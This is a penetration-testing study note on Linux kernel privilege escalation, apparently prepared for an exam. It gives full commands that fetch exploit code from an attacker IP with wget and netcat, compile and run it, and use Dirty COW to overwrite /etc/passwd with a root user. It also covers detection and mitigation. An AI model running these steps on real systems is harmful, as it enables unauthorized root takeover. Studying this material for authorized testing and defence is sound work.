# Kernel Exploits — Local Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** The target system is running an unpatched Linux kernel with known vulnerabilities (e.g., Dirty COW, Netfilter flaws), common in legacy systems excluded from patching due to compatibility constraints.
>
> **FLOW:** ENUMERATE (`uname -a`) → MATCH CVE → TRANSFER EXPLOIT → COMPILE → EXECUTE → VERIFY
>
> **PRIMARY CHECKS:** `uname -a` → `cat /etc/*-release` → `which gcc`
>
> **GOAL:** Execute arbitrary code in kernel space to bypass user-space restrictions and gain immediate `root` privileges.

---

## 🎯 OBJECTIVE

Leverage vulnerabilities within the Linux kernel to execute code with root privileges. Kernel exploits are often the most direct path to root but carry a significant risk of system instability, kernel panics, or data corruption. They are frequently found on legacy systems where patching is deferred to maintain compatibility with specific services or applications.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Quick kernel and OS enumeration
uname -a
cat /etc/lsb-release
cat /etc/os-release

# Check for compiler availability
which gcc g++ make
```

## Manual

### Version Analysis

```bash
# Extract exact kernel version
uname -r
# Example output: 4.4.0-116-generic

# Extract OS distribution and version
cat /etc/lsb-release
# Example output:
# DISTRIB_ID=Ubuntu
# DISTRIB_RELEASE=16.04
# DISTRIB_CODENAME=xenial
# DISTRIB_DESCRIPTION="Ubuntu 16.04.4 LTS"
```

### Exploit Research

```bash
# Search local ExploitDB (if available)
searchsploit linux kernel 4.4.0

# External research (via attacker machine)
# Query: "linux 4.4.0-116-generic exploit" or "Ubuntu 16.04 kernel privilege escalation"
```

> [!CHECK]  
> **Critical Considerations:**
> - **Compiler Availability:** Is `gcc` installed on the target, or must the exploit be cross-compiled and transferred as a static binary?
> - **Kernel Architecture:** Is the target `x86_64`, `i686`, or `ARM`? The exploit must match.
> - **Patching Status:** Some systems backport patches without changing the kernel version string. Test in a controlled manner first.

---

# 🧭 02 — DECISION TREE

```text
                     KERNEL VERSION IDENTIFIED
                          │
                          ▼
                 Search ExploitDB / Google for 
                 matching CVEs (e.g., Dirty COW)
                          │
                          ▼
                 Is a reliable PoC available?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Can we compile   Move to user-space
              on target?       vectors (SUID, Cron, 
                    │          Sudo, etc.)
                   YES
                    │
                    ▼
              Transfer source code 
              (or pre-compiled static binary)
                    │
                    ▼
              Compile (if needed) & 
              Execute Exploit
                    │
                    ▼
                  ROOT 
           (or Kernel Panic 🪦)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — General Kernel Exploit Workflow

> [!WHEN]  
> A known vulnerability exists for the target kernel version, and a Proof of Concept (PoC) is available.

### TRANSFER

```bash
# From attacker machine to target (if wget/curl is available)
wget http://172.16.5.200/kernel_exploit.c -O /tmp/exploit.c

# OR transfer via netcat
# Attacker: nc -q 1 172.16.5.25 4444 < exploit.c
# Target: nc -l -p 4444 > /tmp/exploit.c
```

### COMPILE

```bash
# Compile the exploit on the target system
gcc /tmp/exploit.c -o /tmp/kernel_exploit

# Set executable permissions
chmod +x /tmp/kernel_exploit

# (Alternative) If gcc is missing, transfer a statically compiled binary:
# Attacker: gcc -static exploit.c -o exploit
```

### EXECUTE

```bash
# Run the exploit
/tmp/kernel_exploit

# Example output:
# task_struct = ffff8800b71d7000
# uidptr = ffff8800b95ce544
# spawning root shell
```

---

## Attack Vector 2 — Dirty COW (CVE-2016-5195)

> [!WHEN]  
> The kernel is between 2.6.22 and 4.8.3 (e.g., Ubuntu 16.04 default kernel). This is a race condition in the copy-on-write (COW) mechanism of the Linux kernel's memory management subsystem.

### EXPLOIT

```bash
# 1. Download a reliable Dirty COW PoC (e.g., firefart's dirty.c)
wget https://raw.githubusercontent.com/FireFart/dirtycow/master/dirty.c -O /tmp/dirty.c

# 2. Compile with pthread library
gcc -pthread /tmp/dirty.c -o /tmp/dirty -lcrypt

# 3. Execute the exploit, providing a new root password
/tmp/dirty <NEW_ROOT_PASSWORD>

# 4. The exploit overwrites /etc/passwd, creating a 'firefart' user with UID 0.
# Switch to the new user:
su firefart
# Password: <NEW_ROOT_PASSWORD>
```

### VERIFY

```bash
whoami
id
# Expected: uid=0(firefart) gid=0(root) groups=0(root)
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
whoami
id
cat /root/root.txt  # If applicable
```

> [!SUCCESS]  
> Confirm that the security context actually changed to `root` (uid=0). If the shell is unstable or commands hang, the kernel may be partially corrupted.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Kernel exploits modify kernel memory state. True "cleanup" of the exploit's memory artifacts is often impossible without a reboot. Focus on removing the exploit binaries and restoring modified files (like `/etc/passwd` if using Dirty COW).

### Remove Exploit Artifacts

```bash
# Remove compiled binaries and source code
rm -f /tmp/kernel_exploit /tmp/exploit.c
rm -f /tmp/dirty /tmp/dirty.c
```

### Restore System State (Dirty COW Specific)

```bash
# If /etc/passwd was overwritten, restore the original backup 
# (Dirty COW PoCs usually create /tmp/passwd.bak)
mv /tmp/passwd.bak /etc/passwd
```

### System Recovery

```bash
# If the system becomes unstable post-exploitation, a reboot is the only 
# reliable way to clear corrupted kernel state.
sudo reboot
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
KERNEL EXPLOITATION
│
├── Kernel version identified (uname -a)?
│      └── YES → Search ExploitDB / Google for CVE
│
├── Reliable PoC found?
│      └── YES → Transfer to target (wget / nc)
│
├── Compiler (gcc) available on target?
│      ├── YES → Compile on target (gcc -pthread ...)
│      └── NO  → Cross-compile statically on attacker machine
│
├── Execute exploit?
│      └── YES → Verify root access
│
└── System stable?
       ├── YES → Clean up binaries / Restore files
       └── NO  → Reboot required to clear kernel panic state
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check kernel version|`uname -a` / `uname -r`|
|Check OS version|`cat /etc/lsb-release` / `cat /etc/os-release`|
|Search local exploits|`searchsploit linux kernel <version>`|
|Check for compiler|`which gcc g++ make`|
|Transfer exploit|`wget http://172.16.5.25/exploit.c -O /tmp/exploit.c`|
|Compile standard exploit|`gcc exploit.c -o exploit && chmod +x exploit`|
|Compile Dirty COW|`gcc -pthread dirty.c -o dirty -lcrypt`|
|Verify root access|`whoami` / `id`|
|Clean up binaries|`rm -f /tmp/exploit /tmp/exploit.c`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Kernel Memory Corruption|Kernel logs (`dmesg`) showing OOPS, panics, or unexpected segfaults|Regular kernel patching cycles; enable KASLR|
|Exploit Compilation|Audit logs showing `gcc` execution by non-root users in `/tmp`|Restrict compilation tools on production; mount `/tmp` as `noexec`|
|Dirty COW Execution|File Integrity Monitoring (FIM) alerts on `/etc/passwd` or `/etc/shadow` modifications|Update kernel to >= 4.8.3 or apply vendor backports|
|Static Binary Execution|Unusual process execution from `/tmp` or `/dev/shm`|Deploy EDR solutions; enforce strict execution policies|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the kernel is running."**
> 
> The vulnerability is **an unpatched flaw in the kernel's core logic (e.g., memory management, networking, or syscall handling) that allows a low-privileged user to manipulate kernel state and elevate privileges.**

> [!TLDR]  
> **1. Run `uname -a` → 2. Match version to CVE → 3. Verify compiler or cross-compile → 4. Transfer & Execute → 5. Verify root → 6. Delete binaries → 7. Reboot if unstable.**

> [!WARNING]  
> **Kernel exploits are weapons of last resort.** They carry a high risk of crashing the target system (Kernel Panic). Always attempt user-space misconfigurations (SUID, Cron, Sudo, Groups) before resorting to kernel exploitation. **Never** run untested kernel exploits against production systems without explicit, documented authorization and a verified backup/rollback plan.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

